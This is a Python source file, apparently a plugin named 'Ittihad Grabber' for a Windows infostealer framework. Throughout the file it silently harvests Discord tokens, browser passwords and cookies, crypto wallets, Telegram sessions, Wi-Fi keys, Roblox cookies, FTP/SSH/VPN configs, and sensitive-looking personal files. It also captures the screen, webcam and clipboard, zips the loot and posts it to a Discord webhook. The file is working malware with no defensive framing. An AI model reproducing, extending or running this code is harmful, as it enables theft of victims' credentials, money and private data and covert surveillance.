import os, io, re, json, time, glob, shutil, socket, zipfile, tempfile, subprocess, ctypes, ctypes.wintypes as wt, platform, uuid
from core.proto import b64
from plugins import stealer as st

NAME = "grabber"
_HIDE = 0x08000000


def _run(cmd, timeout=45, shell=False, cwd=None):
    try:
        p = subprocess.run(cmd, capture_output=True, timeout=timeout, shell=shell, creationflags=_HIDE, cwd=cwd)
        return (p.stdout + p.stderr).decode("utf-8", "ignore")
    except Exception:
        return ""


def _copy_common(dst, stats):
    base = os.path.expandvars(r"%USERPROFILE%")
    folders = ["Desktop", "Documents", "Downloads", "Pictures", "Music", "Videos", "OneDrive"]
    exts = (".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".csv", ".json", ".xml", ".ini",
            ".png", ".jpg", ".jpeg", ".zip", ".rar", ".kdbx", ".ovpn", ".rdp", ".log", ".wallet")
    keys = ("pass", "secret", "account", "wallet", "backup", "key", "token", "seed", "recovery", "2fa")
    total = 0
    for folder in folders:
        src_dir = os.path.join(base, folder)
        if not os.path.isdir(src_dir):
            continue
        for dp, _, files in os.walk(src_dir):
            if dp.count(os.sep) - src_dir.count(os.sep) > 2:
                continue
            for fn in files:
                low = fn.lower()
                full = os.path.join(dp, fn)
                try:
                    size = os.path.getsize(full)
                except OSError:
                    continue
                if size > 3 * 1024 * 1024 or size == 0:
                    continue
                if not (low.endswith(exts) or any(k in low for k in keys)):
                    continue
                try:
                    dest = os.path.join(dst, os.path.relpath(full, base))
                    os.makedirs(os.path.dirname(dest), exist_ok=True)
                    shutil.copy2(full, dest)
                    total += 1
                    stats["files"] += 1
                except Exception:
                    pass
                if total > 1200:
                    return


def _config_files(dst, stats):
    targets = {
        "FileZilla": [r"%APPDATA%\FileZilla\recentservers.xml", r"%APPDATA%\FileZilla\filezilla.xml",
                      r"%APPDATA%\FileZilla\sitemanager.xml"],
        "WinSCP": [r"%APPDATA%\WinSCP.ini"],
        "PuTTY": [r"%APPDATA%\putty\sessions"],
        "Steam": [r"%PROGRAMFILES(X86)%\Steam\config\loginusers.vdf", r"%PROGRAMFILES(X86)%\Steam\config\config.vdf"],
        "Discord": [r"%APPDATA%\discord\Local State"],
        "Telegram": [r"%APPDATA%\Telegram Desktop\tdata\key_datas"],
        "NordVPN": [r"%LOCALAPPDATA%\NordVPN\UserData"],
        "OpenVPN": [r"%APPDATA%\OpenVPN"],
    }
    for name, paths in targets.items():
        for pat in paths:
            src = os.path.expandvars(pat)
            if os.path.isfile(src) and os.path.getsize(src) < 4 * 1024 * 1024:
                try:
                    dest = os.path.join(dst, "Configs", name, os.path.basename(src))
                    os.makedirs(os.path.dirname(dest), exist_ok=True)
                    shutil.copy2(src, dest)
                    stats["files"] += 1
                except Exception:
                    pass
            elif os.path.isdir(src):
                for dp, _, fs in os.walk(src):
                    for fn in fs:
                        full = os.path.join(dp, fn)
                        try:
                            if os.path.getsize(full) > 2 * 1024 * 1024:
                                continue
                            dest = os.path.join(dst, "Configs", name, os.path.relpath(full, src))
                            os.makedirs(os.path.dirname(dest), exist_ok=True)
                            shutil.copy2(full, dest)
                            stats["files"] += 1
                        except Exception:
                            pass


def _system_txt(dst, stats):
    sysdir = os.path.join(dst, "System")
    os.makedirs(sysdir, exist_ok=True)
    wanted = {
        "SystemInfo.txt": ["systeminfo"],
        "TaskList.txt": ["tasklist", "/FO", "LIST"],
        "MacAddresses.txt": ["getmac"],
        "IpConfig.txt": ["ipconfig", "/all"],
        "Netstat.txt": ["netstat", "-ano"],
        "Drivers.txt": ["driverquery", "/FO", "TABLE"],
        "ProductKey.txt": ["powershell", "-NoP", "-Command",
                            "(Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SoftwareProtectionPlatform').BackupProductKeyDefault"],
        "Antivirus.txt": ["powershell", "-NoP", "-Command",
                          "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select displayName,productState | Format-List"],
        "Hotfix.txt": ["powershell", "-NoP", "-Command",
                       "Get-HotFix | Select-Object -ExpandProperty HotFixID"],
    }
    for fn, cmd in wanted.items():
        out = _run(cmd, timeout=60).strip()
        if out:
            try:
                with open(os.path.join(sysdir, fn), "w", encoding="utf-8", errors="ignore") as f:
                    f.write(out)
                stats["system"] += 1
            except Exception:
                pass
    try:
        clip = _run(["powershell", "-NoP", "-Command", "Get-Clipboard"], timeout=20).strip()
        if clip:
            with open(os.path.join(sysdir, "Clipboard.txt"), "w", encoding="utf-8", errors="ignore") as f:
                f.write(clip)
            stats["system"] += 1
    except Exception:
        pass


def _tree(dst, stats):
    base = os.path.expandvars(r"%USERPROFILE%")
    out_dir = os.path.join(dst, "Directories")
    for name in ("Desktop", "Documents", "Downloads", "Pictures", "Videos"):
        d = os.path.join(base, name)
        if not os.path.isdir(d):
            continue
        out = _run(["cmd", "/c", "tree /A /F"], timeout=40, cwd=d)
        try:
            os.makedirs(out_dir, exist_ok=True)
            with open(os.path.join(out_dir, name + ".txt"), "w", encoding="utf-8", errors="ignore") as f:
                f.write(out)
            stats["system"] += 1
        except Exception:
            pass


def _ip_info():
    import urllib.request
    try:
        with urllib.request.urlopen(
                "http://ip-api.com/json/?fields=status,query,isp,city,regionName,country,timezone,mobile,proxy,hosting",
                timeout=6) as r:
            d = json.loads(r.read().decode("utf-8", "replace"))
        if d.get("status") != "success":
            return ""
        return (f"IP: {d.get('query')}\nISP: {d.get('isp')}\nCity: {d.get('city')}\nRegion: {d.get('regionName')}\n"
                f"Country: {d.get('country')}\nTimezone: {d.get('timezone')}\nMobile: {d.get('mobile')}\n"
                f"Proxy/VPN: {d.get('proxy')}\nHosting: {d.get('hosting')}")
    except Exception:
        return ""


def _screenshot_bytes():
    try:
        from plugins import screenshot
        res = screenshot.run([])
        if res.get("ok") and res.get("data"):
            return res.get("format", "png"), b64_decode(res["data"])
    except Exception:
        pass
    return None, None


def b64_decode(s):
    import base64
    return base64.b64decode(s)


def _webcam(dst, stats):
    camdir = os.path.join(dst, "Webcam")
    os.makedirs(camdir, exist_ok=True)
    got = 0
    try:
        from plugins import webcam as _wc
        res = _wc.snap([])
        for it in (res.get("items") or []) if isinstance(res, dict) else []:
            raw = b64_decode(it["data"])
            with open(os.path.join(camdir, it.get("name") or f"cam{got}.jpg"), "wb") as f:
                f.write(raw)
            got += 1
    except Exception:
        got = 0
    if got:
        stats["webcam"] = got
    else:
        shutil.rmtree(camdir, ignore_errors=True)


def _roblox_cookies():
    import winreg
    out = []
    for root in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
        try:
            k = winreg.OpenKey(root, r"SOFTWARE\Roblox\RobloxStudioBrowser\roblox.com")
            try:
                val, _ = winreg.QueryValueEx(k, ".ROBLOSECURITY")
                for m in re.findall(r"_|WARNING:-DO-NOT-SHARE-THIS[^;]+", val):
                    out.append(m)
            finally:
                winreg.CloseKey(k)
        except Exception:
            pass
    return out


def _post_webhook(url, filename, raw, caption=""):
    import urllib.request
    boundary = "----ittihad" + uuid.uuid4().hex
    parts = []
    payload = json.dumps({"username": "Ittihad Grabber", "content": caption or "New grab"})
    parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n{payload}\r\n".encode())
    parts.append(
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{filename}\"\r\n"
        f"Content-Type: application/zip\r\n\r\n".encode()
    )
    parts.append(raw)
    parts.append(f"\r\n--{boundary}--\r\n".encode())
    body = b"".join(parts)
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "Mozilla/5.0",
    })
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status in (200, 204)
    except Exception:
        return False


def grab(args=None):
    args = args or []
    webhook = ""
    if args:
        webhook = args[0].strip()
    stats = {"discord": 0, "logins": 0, "cookies": 0, "history": 0, "autofill": 0, "wallets": 0,
             "telegram": 0, "firefox": 0, "wifi": 0, "files": 0, "system": 0, "webcam": 0,
             "games": {}, "screenshot": 0}
    tmp = tempfile.mkdtemp(prefix="ittihad_grab_")
    try:
        with zipfile.ZipFile(os.path.join(tmp, "data.zip"), "w", zipfile.ZIP_DEFLATED) as zf:
            stats["discord"] = st._discord(zf, with_info=True)
            for label, bases in st.BROWSERS.items():
                for base in bases:
                    st._browser_family(zf, label, os.path.expandvars(base), stats)
            st._firefox(zf, stats)
            stats["wallets"] = st._wallets(zf)
            stats["telegram"] = st._telegram(zf)
            stats["wifi"] = st._wifi(zf)
            stats["games"] = st._games(zf)
            rc = _roblox_cookies()
            if rc:
                zf.writestr("games/roblox_cookies.txt", "\n".join(sorted(set(rc))))
            info = _ip_info()
            if info:
                zf.writestr("System/IPInfo.txt", info)
        # materialize inner archive so other collectors can write plain files
        inner = zipfile.ZipFile(os.path.join(tmp, "data.zip"))
        inner.extractall(os.path.join(tmp, "root"))
        inner.close()
        os.remove(os.path.join(tmp, "data.zip"))
        root = os.path.join(tmp, "root")
        _system_txt(root, stats)
        _tree(root, stats)
        _config_files(root, stats)
        _copy_common(root, stats)
        fmt, shot = _screenshot_bytes()
        if shot:
            with open(os.path.join(root, f"Screenshot.{fmt}"), "wb") as f:
                f.write(shot)
            stats["screenshot"] = 1
        _webcam(root, stats)
        system_info = {
            "host": socket.gethostname(), "user": os.environ.get("USERNAME", ""),
            "os": platform.platform(), "arch": platform.machine(), "cpu": platform.processor(),
            "mac": ":".join(f"{b:02x}" for b in uuid.getnode().to_bytes(6, "big")),
            "py": platform.python_version(), "cwd": os.getcwd(), "pid": os.getpid(),
            "admin": bool(_is_admin()),
        }
        with open(os.path.join(root, "_stats.json"), "w", encoding="utf-8") as f:
            json.dump({"stats": stats, "system": system_info}, f, indent=2)
        summary = "\n".join(
            [f"{'=' * 12} Ittihad Grabber {'=' * 12}",
             f"User: {system_info['user']}@{system_info['host']}  OS: {system_info['os']}  Admin: {system_info['admin']}",
             f"MAC: {system_info['mac']}", info,
             "", "Counts:"] + [f"  {k:<10} {v}" for k, v in stats.items() if k != "games"] +
            ["  games      " + str(stats.get("games"))]
        )
        with open(os.path.join(root, "_summary.txt"), "w", encoding="utf-8", errors="ignore") as f:
            f.write(summary)
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=6) as zf:
            for dp, _, files in os.walk(root):
                for fn in files:
                    full = os.path.join(dp, fn)
                    try:
                        zf.write(full, os.path.relpath(full, root))
                    except Exception:
                        pass
        raw = out.getvalue()
        note = ""
        if webhook and ("/api/webhooks/" in webhook):
            if len(raw) <= 8 * 1024 * 1024:
                ok = _post_webhook(webhook, f"Ittihad-{socket.gethostname()}.zip", raw,
                                   caption=f"**Ittihad Grabber** | `{system_info['user']}@{system_info['host']}`")
                note = " | webhook sent" if ok else " | webhook failed"
            else:
                note = " | webhook skipped (too big)"
        return {"ok": True, "name": "grabber_loot.zip", "size": len(raw), "data": b64(raw),
                "stats": {k: v for k, v in stats.items() if k != "games"}, "output": note.strip(" |") or None}
    except Exception as e:
        return {"ok": False, "error": str(e)}
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def _is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() == 1
    except Exception:
        return False


COMMANDS = {"grab": grab}
